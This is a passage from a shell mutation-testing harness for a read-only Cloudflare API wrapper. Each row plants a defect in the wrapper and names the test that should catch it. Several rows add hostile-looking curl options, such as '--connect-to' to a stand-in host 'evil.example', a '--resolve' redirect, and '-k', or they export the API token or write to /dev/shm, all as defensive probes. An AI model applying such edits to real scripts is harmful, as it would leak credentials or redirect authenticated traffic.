  # --- host_literal_only (#12742 R1/R2): each anchor and bound of the whole-expression shape check ---
  mutate "W2.5 hostlit without the \A anchor" "host_literal[B]: a leading space is not host_literal_only" proj:records 'test("\\A\\(http' 'test("\\(http'
  mutate "W2.6 hostlit end anchor relaxed to \$" "host_literal[B]: a trailing newline is not host_literal_only" proj:records '\\)\\z");' '\\)$");'
  mutate "W2.7 hostlit without the end anchor" "host_literal[B]: a negation, a trailing clause" "proj:basic,proj:records" '\\)\\z");' '\\)");'
  mutate "W2.8 hostlit host length unbounded" "host_literal[B]: an uppercase host or a 254-character host" proj:records '"[a-z0-9.-]{1,253}"' '"[a-z0-9.-]+"'
  mutate "W2.9 hostlit host class admits uppercase" "host_literal[B]: an uppercase host or a 254-character host" proj:records '"[a-z0-9.-]{1,253}"' '"[A-Za-z0-9.-]{1,253}"'
  mutate "W2.10 host_literal_only hard-coded true" "host_literal[B]: a missing or non-string expression" "proj:basic,proj:records" 'host_literal_only: (.expression | hostlit)' 'host_literal_only: true'
  mutate "W2.11 hostlit without the string guard" "host_literal[B]: a missing or non-string expression" proj:records 'def hostlit: type == "string" and test(' 'def hostlit: test('
  mutate "W2.12 hostlit accepts any operator" "host_literal[B]: an ne, contains, matches or wildcard operator" proj:records '(eq \"" + hn' '([a-z]+ \"" + hn'
  mutate "W2.13 hostlit accepts ne" "host_literal[B]: an ne, contains, matches or wildcard operator" proj:records '(eq \"" + hn' '((?:eq|ne) \"" + hn'
  mutate "W2.14 hostlit accepts any http field" "host_literal[B]: an http.referer or http.request.uri.path field" proj:records 'test("\\A\\(http\\.host (' 'test("\\A\\(http\\.[a-z.]+ ('
  mutate "W2.15 hostlit host class admits *" "host_literal[B]: a * inside an eq or in-set host" proj:records '"[a-z0-9.-]{1,253}"' '"[a-z0-9.*-]{1,253}"'

  # --- bad-response reasons, preflight, LIMIT, Z-only, hint (W3) ---
  mutate "W3.1 shape reported as a jq failure" "shape[ssl-mode]: a well-formed body of the wrong shape" shape $'    api) unverified api-error 14 ;;\n    *) bad_shape ;;' $'    api) unverified api-error 14 ;;\n    *) bad_jq 1 ;;'
  mutate "W3.2 delete the jq preflight" "tools[ssl-mode]: no jq -> unverified - no-tool (jq)" tools '  [ -x /usr/bin/jq ] || unverified "no-tool (jq)" 14' '  :'
  mutate "W3.3 delete the date preflight" "tools[change-history]: no date -> unverified - no-tool (date)" tools $'  [ -x /usr/bin/date ] || unverified "no-tool (date)" 14\n  now=' $'  :\n  now='
  mutate "W3.4 date message claims GNU date" "tools[fakedate_rel]: the message names only what was measured" tools '[[ ! "$since" =~ $STAMP_RE ]]; then die 64 "refused: date produced no valid UTC stamp"' '[[ ! "$since" =~ $STAMP_RE ]]; then die 64 "refused: date does not support relative times (GNU date required)"'
  mutate "W3.5 LIMIT drifts from 50" "wire[change-history]: URL matches the fixed audit template" wire,source $'\nLIMIT=50\n' $'\nLIMIT=40\n'
  mutate "W3.6 truncated test hardcodes a different limit" "proj[change-history]: 50 rows -> truncated true" proj:basic '>= $limit' '>= 51'
  mutate "W3.7 newest_time by plain max" "newest_time orders a fractional second after the whole second" proj:fields 'newest_time: ($times | max_by(tkey))' 'newest_time: ($times | max)'
  mutate "W3.8 identity tkey" "newest_time orders a fractional second after the whole second" proj:fields 'def tkey: sub("Z$"; "") | if contains(".") then . else . + ".0" end;' 'def tkey: .;'
  mutate "W3.9 accept offset-form timestamps" "an offset-form modified_on prints invalid" "proj:fields,proj:analytics" '(\\.[0-9]{1,9})?Z\\z' '(\\.[0-9]{1,9})?(Z|[+-][0-9]{2}:[0-9]{2})\\z'
  mutate "W3.10 drop the run-under hint" "refuse: unset DOPPLER_* -> the message carries the fixed run-under hint" refuse:words 'no Doppler source set (run under: doppler run -p soleur -c prd_terraform --)' 'no Doppler source set'

  # --- every projected sanitizer (W4) ---
  mutate "W4.1 modified_on without tsn" "proj[ssl-mode]: hostile modified_on is sanitized" proj:fields 'modified_on: ($r.modified_on | tsn)' 'modified_on: $r.modified_on'
  mutate "W4.2 ssl-mode id without idv" "proj[ssl-mode]: hostile id is sanitized" "proj:basic,proj:fields" 'id: ($r.id | idv), value:' 'id: $r.id, value:'
  mutate "W4.3 ssl-mode value without enum" "proj[ssl-mode]: hostile value is sanitized" "proj:basic,proj:fields" 'value: ($r.value | enum)' 'value: $r.value'
  mutate "W4.4 entrypoint id without idv" "proj[config-entrypoint]: hostile entry-id is sanitized" proj:fields 'id: ($r.id | idv), version:' 'id: $r.id, version:'
  mutate "W4.5 version without verstr" "proj[config-entrypoint]: hostile version is sanitized" proj:fields 'version: ($r.version | verstr)' 'version: $r.version'
  mutate "W4.6 last_updated without tsn" "proj[config-entrypoint]: hostile last_updated is sanitized" proj:fields 'last_updated: ($r.last_updated | tsn)' 'last_updated: $r.last_updated'
  mutate "W4.7 rule ref without idv" "proj[config-entrypoint]: hostile rule-ref is sanitized" "proj:basic,proj:fields" 'ref: (.ref | idv)' 'ref: .ref'
  mutate "W4.8 rule ssl without sslv" "proj[config-entrypoint]: hostile rule-ssl is sanitized" "proj:basic,proj:fields" 'then .ssl else null end) | sslv), mentions_app_host' 'then .ssl else null end)), mentions_app_host'
  mutate "W4.9 verstr length unbounded" "proj[config-entrypoint]: hostile version-too-long is sanitized" proj:fields '{1,10}' '+'
  mutate "W4.10 pagerule id without idv" "proj[pagerules-ssl]: hostile rule-id is sanitized" proj:fields 'id: (.id | idv), status:' 'id: .id, status:'
  mutate "W4.11 pagerule status uncoerced" "proj[pagerules-ssl]: hostile status is sanitized" proj:fields 'status: (.status | if . == "active" or . == "disabled" then . else "other" end)' 'status: .status'
  mutate "W4.12 pagerule ssl without sslv" "proj[pagerules-ssl]: hostile ssl is sanitized" proj:fields '.value][0] | sslv)' '.value][0])'
  mutate "W4.13 action type without gk" "proj[change-history]: hostile action-type is sanitized" "proj:basic,proj:fields" 'by_action_type: ([$r[] | ((.action | if type == "object" then .type else null end) | gk)]' 'by_action_type: ([$r[] | ((.action | if type == "object" then .type else null end))]'
  mutate "W4.14 resource type without gk" "proj[change-history]: hostile resource-type is sanitized" "proj:basic,proj:fields" 'by_resource_type: ([$r[] | ((.resource | if type == "object" then .type else null end) | gk)]' 'by_resource_type: ([$r[] | ((.resource | if type == "object" then .type else null end))]'
  mutate "W4.15 audit time filter dropped" "proj[change-history]: hostile action-time is sanitized" "proj:basic,proj:fields" 'select(type == "string" and test(rfc))' 'select(type == "string")'
  mutate_suite suitemut "W4.16 the proj group is dropped from the run loop" "proj floor" proj "for g in source wire refuse token env status xtrace pr""oj proj_tunnel shape tools gql closed selftest; do" "for g in source wire refuse token env status xtrace proj_tunnel shape tools gql closed selftest; do"

  # --- closed argv vector (W5) ---
  mutate "W5.1 duplicated -X GET" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS' '-X GET -X GET -sS'
  mutate "W5.2 second -X POST" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS' '-X GET -X POST -sS'
  mutate "W5.3 glued -XPOST" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS' '-XPOST -sS'
  mutate "W5.4 --connect-to" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS --max-time 20 --max-redirs 0' '-X GET -sS --max-time 20 --max-redirs 0 --connect-to ::evil.example:'
  mutate "W5.5 -k" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS --max-time 20' '-X GET -sS -k --max-time 20'
  mutate "W5.6 --config /dev/null" "wire[ssl-mode]: recorded argv equals the closed vector" wire '--config - "$url"' '--config /dev/null "$url"'
  mutate "W5.7 -K - instead of --config -" "wire[ssl-mode]: the stub refused no flag" wire '--config - "$url"' '-K - "$url"'
  mutate "W5.8 --location-trusted" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS --max-time 20 --max-redirs 0' '-X GET -sS --max-time 20 --max-redirs 0 --location-trusted'
  mutate "W5.9 --resolve" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS --max-time 20 --max-redirs 0' '-X GET -sS --max-time 20 --max-redirs 0 --resolve api.cloudflare.com:443:127.0.0.1'
  mutate "W5.10 --form-string" "wire[ssl-mode]: recorded argv equals the closed vector" wire '-X GET -sS --max-time 20 --max-redirs 0' '-X GET -sS --max-time 20 --max-redirs 0 --form-string a=b'

  # --- ids, xtrace per variable, dispatcher, request census, CURL census, source guards (W6) ---
  mutate "W6.1 unanchored id regex" "refuse: CF_ZONE_ID path-dot-dot -> exit 64" "refuse:hours,refuse:offsets,refuse:ids" "ID_RE='^[0-9a-f]{32}\$'" "ID_RE='[0-9a-f]{32}'"
  mutate "W6.2 id regex accepts uppercase" "refuse: CF_ZONE_ID uppercase -> exit 64" refuse:ids "ID_RE='^[0-9a-f]{32}\$'" "ID_RE='^[0-9a-fA-F]{32}\$'"
  mutate "W6.3 xtrace list drops ZONE_SETTINGS" "xtrace[CF_API_TOKEN_ZONE_SETTINGS alone]: exit 78" xtrace '${CF_API_TOKEN_ZONE_SETTINGS:+x}' ''
  mutate "W6.4 xtrace list drops RULESETS" "xtrace[CF_API_TOKEN_RULESETS alone]: exit 78" xtrace '${CF_API_TOKEN_RULESETS:+x}' ''
  mutate "W6.4b xtrace list drops PAGERULES_READ" "xtrace[CF_API_TOKEN_PAGERULES_READ alone]: exit 78" xtrace '${CF_API_TOKEN_PAGERULES_READ:+x}' ''
  mutate "W6.5 xtrace list drops AUDIT" "xtrace[CF_API_TOKEN_AUDIT alone]: exit 78" xtrace '${CF_API_TOKEN_AUDIT:+x}' ''
  mutate "W6.6 xtrace list drops CF_API_TOKEN" "xtrace[CF_API_TOKEN alone]: exit 78" xtrace '${CF_API_TOKEN:+x}' ''
  mutate "W6.7 3-space quoted extra arm" "parity: dispatcher case labels" source '  *) die 64 "refused: unknown subcommand" ;;' $'   "raw") sub_ssl_mode ;;\n  *) die 64 "refused: unknown subcommand" ;;'
  mutate "W6.8 behavioural extra arm (purge)" "refuse fuzz: name purge" "source,refuse:fuzz" '  *) die 64 "refused: unknown subcommand" ;;' $'  purge) TOKVAR=CF_API_TOKEN_ZONE_SETTINGS; load_credential zone; sub_ssl_mode ;;\n  *) die 64 "refused: unknown subcommand" ;;'
  mutate "W6.9 arm smuggled on an existing line" "census: dispatcher arm terminators == $NARMS" source 'load_credential zone; sub_ssl_mode ;;' 'load_credential zone; sub_ssl_mode ;; hostnames) sub_ssl_mode ;;'
  mutate "W6.10 body-conditional extra request" "census: exactly five cf_get call sites" source,wire $'    ok) : ;;\n    api) unverified api-error 14 ;;' $'    ok) cf_get "$BASE/zones/$CF_ZONE_ID/settings/ssl" ;;\n    api) unverified api-error 14 ;;'
  mutate "W6.11 a URL template tampered" "census: the five cf_get URL templates" source 'pagerules?status=active"' 'pagerules?status=all"'
  mutate "W6.12 CURL conditional override" "census: CURL is assigned exactly once" source $'\nCURL=/usr/bin/curl\n' $'\nCURL=/usr/bin/curl\n[ -n "${CF_CURL:-}" ] && CURL=$CF_CURL\n'
  mutate "W6.13 CURL exported" "census: that one assignment is the column-0 literal" source $'\nCURL=/usr/bin/curl\n' $'\nexport CURL=/usr/bin/curl\n'
  mutate "W6.14 CURL indented override" "census: CURL is assigned exactly once" source $'\nCURL=/usr/bin/curl\n' $'\nCURL=/usr/bin/curl\n  CURL=${CF_CURL:-/usr/bin/curl}\n'
  mutate "W6.15 export TOK" "source: no export of the token" source $'\nTOK=""\n' $'\nexport TOK=""\n'
  mutate "W6.16 tee" "source: no tee" source 'unset SSLKEYLOGFILE' $': | tee /dev/null\nunset SSLKEYLOGFILE'
  mutate "W6.17 /dev/shm" "source: no /dev/shm" source 'unset SSLKEYLOGFILE' $': > /dev/shm/x\nunset SSLKEYLOGFILE'
  mutate "W6.18 exec fd redirection" "source: no exec file-descriptor redirection" source 'unset SSLKEYLOGFILE' $'exec 3>&2\nunset SSLKEYLOGFILE'
  mutate "W6.19 jq --arg" "source: no jq --arg" source 'jq -c --argjson limit' 'jq -c --arg t x --argjson limit'
  mutate "W6.20 env NAME=value prefix" "source: no NAME=value prefix on an env child" source '/usr/bin/env -i /usr/bin/jq -c' '/usr/bin/env -i X=1 /usr/bin/jq -c'
  mutate "W6.21 token variable on a jq line" "census: no token, zone, account or tunnel variable on any jq/date line" source '--argjson limit "$LIMIT"' '--argjson limit "$LIMIT$TOK"'
  mutate "W6.22 xtrace list vs dispatcher TOKVAR" "source: the xtrace refusal list names exactly" source 'TOKVAR=CF_API_TOKEN_AUDIT;' 'TOKVAR=CF_API_TOKEN_AUDITX;'

  # --- analytics: the grammar, the window, the verdicts and the projection (each new behaviour has its own row) ---
  mutate "G1.H1 hours regex accepts zero" "refuse: analytics-health hours zero -> exit 64" "refuse:hours,refuse:offsets" '^[1-9][0-9]{0,2}$' '^[0-9]{1,3}$'
  mutate "G1.H1b hours regex unanchored at the end" "refuse: analytics-health hours trailing-newline -> exit 64" refuse:hours '^[1-9][0-9]{0,2}$' '^[1-9][0-9]{0,2}'
  mutate "G1.H2 the 216 cap check widened" "refuse: analytics-health hours 217 (above the cap) -> exit 64" "refuse:hours,refuse:offsets" 'if [ "$2" -gt "$MAX_HOURS" ]; then' 'if [ "$2" -gt 999 ]; then'
  mutate "G1.H2b MAX_HOURS raised" "refuse: analytics-health hours 217 (above the cap) -> exit 64" "refuse:hours,refuse:offsets" 'MAX_HOURS=216' 'MAX_HOURS=300'
  mutate "G1.H3 hours validated after load_credential" "grammar: analytics-health bad hours with no token set exits 64, not 10" refuse:hours '  analytics-health) need_hours "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; sub_analytics_health ;;' '  analytics-health) TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; need_hours "$@"; sub_analytics_health ;;'
  mutate "G1.H4 the window end is not rounded to the hour" "gql[clock/analytics-health/h1]: the window is" gql '  end=$((10#$t - 10#$t % 3600))' '  end=$((10#$t))'
  mutate "G1.H4b the window start ignores the hours" "gql[clock/analytics-health/h216]: the window is" gql '  start=$((end - HOURS * 3600))' '  start=$((end - 3600))'
  mutate "G1.H5 zones [] maps to exit 11" "zones [] with no errors -> unverified - no-zone-access, exit 14 (not 11)" "proj:analytics,proj:coloerr" '    nozone) unverified no-zone-access 14 ;;' '    nozone) unverified no-zone-access 11 ;;'
  mutate "G1.H5b zones [] maps to bad-response" "zones [] with no errors -> unverified - no-zone-access, exit 14 (not 11)" "proj:analytics,proj:coloerr" '    nozone) unverified no-zone-access 14 ;;' '    nozone) bad_shape ;;'
  mutate "G1.H6 zones longer than one accepted" "two zones -> bad-response (shape), exit 14" "proj:analytics,proj:colo" 'elif (length == 1 and (.[0] | type)' 'elif (length >= 1 and (.[0] | type)'
  mutate "G1.H7 the edge hourly list is not sorted" "proj[analytics-edge-errors]: hourly is sorted ascending by hour then status" proj:analytics 'sort_by([.hour, .status])' '.'
  mutate "G1.H8 truncated threshold off by one" "proj[analytics-edge-errors]: 1000 rows -> truncated true" proj:analytics 'truncated: (($g | length) >= $qlimit)' 'truncated: (($g | length) > $qlimit)'
  mutate "G1.H8b truncated threshold hardcoded high" "proj[analytics-edge-errors]: 1000 rows -> truncated true" proj:analytics 'truncated: (($g | length) >= $qlimit)' 'truncated: (($g | length) >= 5000)'
  mutate "G1.H9 by_status takes the first count instead of the sum" "proj[analytics-edge-errors]: by_status sums the counts per observed status" proj:analytics 'value: (map(.c) | add)' 'value: (map(.c) | first)'
  mutate "G1.H10 the status upper bound widened" "a 600 status -> bad-response (shape)" proj:analytics '. >= 500 and . <= 599' '. >= 500 and . <= 699'
  mutate "G1.H10b the status lower bound widened" "a 499 status -> bad-response (shape)" proj:analytics '. >= 500 and . <= 599' '. >= 400 and . <= 599'
  mutate "G1.H11 the hour regex dropped from the health check" "a hostile hour (EXPR_CANARY) -> bad-response (shape)" proj:analytics '(.dimensions.datetimeHour | type == "string" and test(rfc)) and ((.avg | type)' '(.dimensions.datetimeHour | type == "string") and ((.avg | type)'
  mutate "G1.H12 the count ceiling widened" "a count above 1e12 -> bad-response (shape)" proj:analytics '. >= 0 and . <= 1e12' '. >= 0 and . <= 1e15'
  mutate "G1.H12b the duration ceiling widened" "a p90 above 1e7 -> bad-response (shape)" "proj:analytics,proj:colo" '. >= 0 and . <= 1e7' '. >= 0 and . <= 1e9'
  mutate "G1.H12c a null duration is no longer allowed" "a JSON null duration passes through as null" "proj:analytics,proj:colo" 'def dur: . == null or (type == "number"' 'def dur: (type == "number"'
  mutate "G1.H13 durations are not rounded" "durations are rounded to one decimal" "proj:analytics,proj:colo" 'def r1: if . == null then null else ((. * 10 | round) / 10) end;' 'def r1: .;'
  mutate "G1.H14 an error list is ignored" "api-error message ok is printed" "proj:analytics,proj:message,proj:charset,proj:apierror,proj:coloerr" 'if ((.errors | type) == \"array\" and (.errors | length) > 0) then \"api\" elif' 'if false then \"api\" elif'
  mutate "W1.9 message jq without env -i" "census: every jq/date use is the exact call form" source '  m=$(/usr/bin/env -i /usr/bin/jq -j' '  m=$(/usr/bin/jq -j'
  mutate "W1.10 gql guard jq without env -i" "census: every jq/date use is the exact call form" source '  kind=$(/usr/bin/env -i /usr/bin/jq -r "$JQ_DEFS' '  kind=$(/usr/bin/jq -r "$JQ_DEFS'
  mutate "W1.10b gql guard jq without env -i (HOME is dropped by the closed environment, so the planted-.jq row cannot see it; the call-form census does)" "census: every jq/date use is the exact call form" env,source '  kind=$(/usr/bin/env -i /usr/bin/jq -r "$JQ_DEFS' '  kind=$(/usr/bin/jq -r "$JQ_DEFS'
  mutate "W1.11 the epoch date child without env -i" "census: every jq/date use is the exact call form" source '  t=$(/usr/bin/env -i /usr/bin/date' '  t=$(/usr/bin/date'
  mutate "W1.12 the window-end date child without env -i" "census: every jq/date use is the exact call form" source '  WIN_END=$(/usr/bin/env -i /usr/bin/date' '  WIN_END=$(/usr/bin/date'
  mutate "W1.13 the window-start date child without env -i" "census: every jq/date use is the exact call form" source '  WIN_START=$(/usr/bin/env -i /usr/bin/date' '  WIN_START=$(/usr/bin/date'
  mutate "W3.1g gql shape reported as a jq failure" "shape[analytics-health]: a well-formed body of the wrong shape" shape $'    nozone) unverified no-zone-access 14 ;;\n    *) bad_shape ;;' $'    nozone) unverified no-zone-access 14 ;;\n    *) bad_jq 1 ;;'
  mutate "W3.3g delete the analytics date preflight" "tools[analytics-health]: no date -> unverified - no-tool (date), exit 14" tools $'  [ -x /usr/bin/date ] || unverified "no-tool (date)" 14\n  t=' $'  :\n  t='
  mutate "W3.2g delete the jq preflight call in cf_graphql" "tools[analytics-health]: no jq -> curl never called" tools $'  local body="$1" esc out rc\n  preflight' $'  local body="$1" esc out rc\n  :'
  mutate "W5.1p POST vector duplicated -X" "wire[analytics-health]: recorded argv equals the closed vector" wire '-X POST -sS' '-X POST -X POST -sS'
  mutate "W5.3p POST vector glued -XPOST" "wire[analytics-health]: recorded argv equals the closed vector" wire '-X POST -sS' '-XPOST -sS'
  mutate "W5.4p POST vector --connect-to" "wire[analytics-health]: recorded argv equals the closed vector" wire '-X POST -sS --max-time 20 --max-redirs 0' '-X POST -sS --max-time 20 --max-redirs 0 --connect-to ::evil.example:'
  mutate "W5.6p POST vector --config /dev/null" "wire[analytics-health]: recorded argv equals the closed vector" wire '--config - "$GQL_URL"' '--config /dev/null "$GQL_URL"'
  mutate "W5.7p POST body on argv (-d)" "wire[analytics-health]: recorded argv equals the closed vector" wire '--config - "$GQL_URL"' '-d "$esc" --config - "$GQL_URL"'

  # --- the per-colo read (#12846), Guard 1: only the compiled-in query with wrapper-computed stamps ---
  mutate "G1.C1 the raw offset is appended to the colo body" "gql[analytics-health-colo/h100o250]: the masked body equals the compiled-in constant" gql '  body=$(gql_fill "$GQL_COLO_TPL")' '  body=$(gql_fill "$GQL_COLO_TPL")$END_OFFSET'
  mutate "G1.C2 the offset moves the window start only" "gql[clock/analytics-health-colo/h1o527]: the window is" gql $'  end=$((end - END_OFFSET * 3600))\n  start=$((end - HOURS * 3600))' $'  start=$((end - HOURS * 3600 - END_OFFSET * 3600))'
  mutate "G1.C4 the colo dispatcher arm removed" "census: dispatcher arm terminators == $NARMS" source $'  analytics-health-colo) need_colo_args "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; sub_analytics_health_colo ;;\n' ''
  mutate "G1.C5 a fourth cf_graphql caller (the colo call repeated)" "source: exactly $NGQL cf_graphql callers" source $'  body=$(gql_fill "$GQL_COLO_TPL")\n  cf_graphql "$body"' $'  body=$(gql_fill "$GQL_COLO_TPL")\n  cf_graphql "$body"\n  cf_graphql "$body"'
  mutate "G1.C6 the colo template limit changed without QLIMIT" "QLIMIT's value inside sub_analytics_health_colo equals the colo query's limit" source 'httpRequestsAdaptiveGroups(limit:10000,' 'httpRequestsAdaptiveGroups(limit:9000,'
  mutate "G1.Q1c QLIMIT no longer equals the colo template limit" "QLIMIT's value inside sub_analytics_health_colo equals the colo query's limit" source $'  QLIMIT=10000\n' $'  QLIMIT=9999\n'
  mutate "G1.C7 the window start is taken before the offset" "gql[clock/analytics-health-colo/h1o527]: the window is" gql $'  end=$((end - END_OFFSET * 3600))\n  start=$((end - HOURS * 3600))' $'  start=$((end - HOURS * 3600))\n  end=$((end - END_OFFSET * 3600))'
  mutate "G1.C8 the colo truncated test off by one" "proj[analytics-health-colo]: 10000 rows -> truncated true" proj:cap 'truncated: ($qlimit <= ($g | length))' 'truncated: ($qlimit < ($g | length))'
  mutate_suite suitemut "G1.C9 harness: check_body compares every arm with the health template" "gql[analytics-health-colo/h1o0]: the masked body equals the compiled-in constant" gql 'tpl=$(tpl''_of "$sub")' 'tpl=$TPL''_HEALTH'
  mutate_suite suitemut "G1.C10 harness: the fake clock ignores the variant (the real clock answers)" "gql[clock/analytics-health-colo/h1o527]: under the fake clock the end stamp" gql 'then echo %s; else exec /usr/bin/date "$@"; fi\n'"'"' "$FAKE''_T"' 'then exec /usr/bin/date "$@"; else exec /usr/bin/date "$@"; fi\n'"'"' "$FAKE''_T"'
  mutate "G1.C11 the zone is passed to the projection jq by --arg" "source: no jq --arg" source '--argjson hours "$HOURS" "$JQ_DEFS $1"' '--argjson hours "$HOURS" --arg zone "$CF_ZONE_ID" "$JQ_DEFS $1"'
  mutate "D1.M1 the colo arm drops the prefix argument" "proj[analytics-health-colo]: line 2 begins with the spliced zone and window_end prefix" proj ' "$(printf '"'"'"zone":"%s","window_end":"%s"'"'"' "$CF_ZONE_ID" "$WIN_END")"' ''
  mutate "D1.M2 the splice line deleted" "proj[analytics-health-colo]: line 2 begins with the spliced zone and window_end prefix" proj:colo $'    res="{$2,${res#\\{}"\n' ''
  mutate "D1.M3 analytics-health gets the same prefix" "source: exactly one project call passes a second argument" "proj:analytics,source" 'not host- or requestSource-scoped", series: [$g[] | {hour: .dimensions.datetimeHour, count: .count, avg_ms: (.avg.originResponseDurationMs | r1), p50_ms: (.quantiles.originResponseDurationMsP50 | r1), p90_ms: (.quantiles.originResponseDurationMsP90 | r1)}]}'"'" 'not host- or requestSource-scoped", series: [$g[] | {hour: .dimensions.datetimeHour, count: .count, avg_ms: (.avg.originResponseDurationMs | r1), p50_ms: (.quantiles.originResponseDurationMsP50 | r1), p90_ms: (.quantiles.originResponseDurationMsP90 | r1)}]}'"'"' "$(printf '"'"'"zone":"%s"'"'"' "$CF_ZONE_ID")"'
  mutate "D1.M4 the splice accepts a projection holding a newline" "proj[analytics-health-colo]: a colo projection that emits two-values is bad-response (shape)" proj:coloerr $'*$\'\\n\'*) bad_shape ;;' $'*$\'\\n\'*) : ;;'
  mutate "D5.M1 END_OFFSET defaulted from the environment (END_OFFSET is dropped by the closed environment, so the default-form census is the row)" "source: Q11.R3 the only \${NAME-default} style expansions" gql,source $'\nEND_OFFSET=0\n' $'\n: "${END_OFFSET:=0}"\n'

  # --- the per-colo read, Guard 2: the two caller integers are refused before any credential or request ---
  mutate "G2.C1 MAX_OFFSET raised to 528" "refuse: analytics-health-colo H=1 O=528 (offset over, span within 743) -> exit 64" refuse:offsets $'\nMAX_OFFSET=527\n' $'\nMAX_OFFSET=528\n'
  mutate "G2.C2 the offset regex accepts a leading zero" "refuse: analytics-health-colo offset leading-zero -> exit 64" refuse:offsets '^(0|[1-9][0-9]{0,2})$' '^[0-9]{1,3}$'
  mutate "G2.C3 need_colo_args runs after load_credential" "refuse: analytics-health-colo offset negative with no token set -> exit 64 (not 10)" refuse:offsets 'analytics-health-colo) need_colo_args "$@"; TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; sub_analytics_health_colo ;;' 'analytics-health-colo) TOKVAR=CF_API_TOKEN_ANALYTICS_READ; load_credential zone; need_colo_args "$@"; sub_analytics_health_colo ;;'
  mutate "G2.C4 the colo arm validates with need_hours (arity 2)" "grammar: analytics-health-colo at 216/527 is accepted and sent once" refuse:offsets 'analytics-health-colo) need_colo_args "$@";' 'analytics-health-colo) need_hours "$@";'
  mutate "G2.C5 a fourth argument accepted after a valid third" "refuse: analytics-health-colo with a fourth argument -> exit 64" refuse:offsets 'if [ "$#" -ne 3 ]; then' 'if [ "$#" -lt 3 ]; then'
  mutate "G2.C7 the offset refusal echoes the value" "refuse: analytics-health-colo offset negative -> exit 64, its own fixed message" refuse:offsets 'die 64 "refused: end offset must be a whole number from 0 to $MAX_OFFSET"' 'die 64 "refused: end offset $3 must be a whole number from 0 to $MAX_OFFSET"'
  mutate_suite suitemut "G2.C8 harness: the colo refusal check only tests the exit code" "refuse control: a 64 that made a curl call fails the colo refusal check" refuse:offsets '[[ "$RC" == 64 && "$(ncalls)" == 0 && "$ERR" == "$''1" && "$OUT" != *" ok"* ]]' '[[ "$RC" == 64 ]]'
  mutate "G2.C9 the offset regex widened to any digit run" "refuse: analytics-health-colo offset four-digits -> exit 64, its own fixed message" refuse:offsets '^(0|[1-9][0-9]{0,2})$' '^(0|[1-9][0-9]*)$'
  mutate "G2.C10 a widened regex with a -gt bound (rc 2 skips the refusal)" "refuse: analytics-health-colo offset twenty-digits -> exit 64, its own fixed message" refuse:offsets $'  if [[ ! "$3" =~ ^(0|[1-9][0-9]{0,2})$ ]]; then die 64 "refused: end offset must be a whole number from 0 to $MAX_OFFSET"; fi\n  [ "$3" -le "$MAX_OFFSET" ] || die 64 "refused: end offset is above the maximum of $MAX_OFFSET"' $'  if [[ ! "$3" =~ ^(0|[1-9][0-9]*)$ ]]; then die 64 "refused: end offset must be a whole number from 0 to $MAX_OFFSET"; fi\n  [ "$3" -gt "$MAX_OFFSET" ] && die 64 "refused: end offset is above the maximum of $MAX_OFFSET"'

  # --- the per-colo read, Guard 3: a Cloudflare value reaches output only in its checked shape (CLO condition 1(e)) ---
  mutate "G3.1 the projection prints the raw coloCode" "proj[analytics-health-colo]: a lowercase colo projects null" proj:colo 'colo: (.dimensions.coloCode | colo),' 'colo: .dimensions.coloCode,'
  mutate "G3.2 the inline on-the-hour test replaced by rfc" "proj[analytics-health-colo]: an hour not on the hour (2026-11-07T23:30:00Z) -> bad-response (shape)" proj:colo 'test("\\A[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:00:00Z\\z")' 'test(rfc)'
  mutate "G3.3 the coloCode type clause dropped from the guard" "proj[analytics-health-colo]: a numeric coloCode -> bad-response (shape)" proj:colo ' and (.dimensions.coloCode == null or (.dimensions.coloCode | type) == "string")' ''
  mutate "G3.4 the series sorted on the raw coloCode before colo runs" "the series sorts on the cleaned colo (an hour holding AMS and lhr lists null first)" proj:colo 'series: ([$g[] | {hour: .dimensions.datetimeHour, colo: (.dimensions.coloCode | colo), count: .count, avg_ms: (.avg.originResponseDurationMs | r1), p50_ms: (.quantiles.originResponseDurationMsP50 | r1), p90_ms: (.quantiles.originResponseDurationMsP90 | r1)}] | sort_by([.hour, .colo]))' 'series: [($g | sort_by([.dimensions.datetimeHour, .dimensions.coloCode]))[] | {hour: .dimensions.datetimeHour, colo: (.dimensions.coloCode | colo), count: .count, avg_ms: (.avg.originResponseDurationMs | r1), p50_ms: (.quantiles.originResponseDurationMsP50 | r1), p90_ms: (.quantiles.originResponseDurationMsP90 | r1)}]'
  mutate "G3.4b the series not sorted at all" "proj[analytics-health-colo]: the series is sorted by hour then colo whatever the input order" proj:colo '] | sort_by([.hour, .colo]))}' '] | .)}'
  mutate "G3.5 the colo def widened to four letters" "proj[analytics-health-colo]: a four-letter colo projects null" proj:colo 'def colo: if type == "string" and test("\\A[A-Z]{3}\\z")' 'def colo: if type == "string" and test("\\A[A-Z]{3,4}\\z")'

  # --- the harness itself (W6 h, i, j) ---
  MUT_KIND=wholesale mutate_kind "W6.23 harness: a wholesale break exceeds the distinct-failure bound" "" all $'\nset -uo pipefail\n' $'\nexit 3\nset -uo pipefail\n'
  d="$WORK/mut.negctl"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  cp "$PROD" "$d/cf.sh"
  launch negctl "harness: the no() negative control" "deliberate failing assertion" "$d" selftest
  mutate_suite invert "W6.24 harness: the summary no longer exits non-zero on a failure" "deliberate failing assertion" selftest 'if [[ "$fa''il" -gt 0 ]]; then exit 1; fi' 'if [[ "$fa''il" -gt 0 ]]; then :; fi'
  mutate_suite invert "W6.25 harness: no() stops counting a failure" "deliberate failing assertion" selftest 'no() { fa''il=$((fa''il + 1)); printf' 'no() { printf'
  mutate_suite negscratch "W6.26 harness: the cleanup trap no longer removes the scratch directory" "" selftest 'if [[ -n "${WO''RK:-}" ]]; then rm -rf -- "${WO''RK:?}"; fi' ':'

  # --- CTO ruling Q11: the five one-line seat edits that passed the suite before the closed censuses, each with the row it reds ---
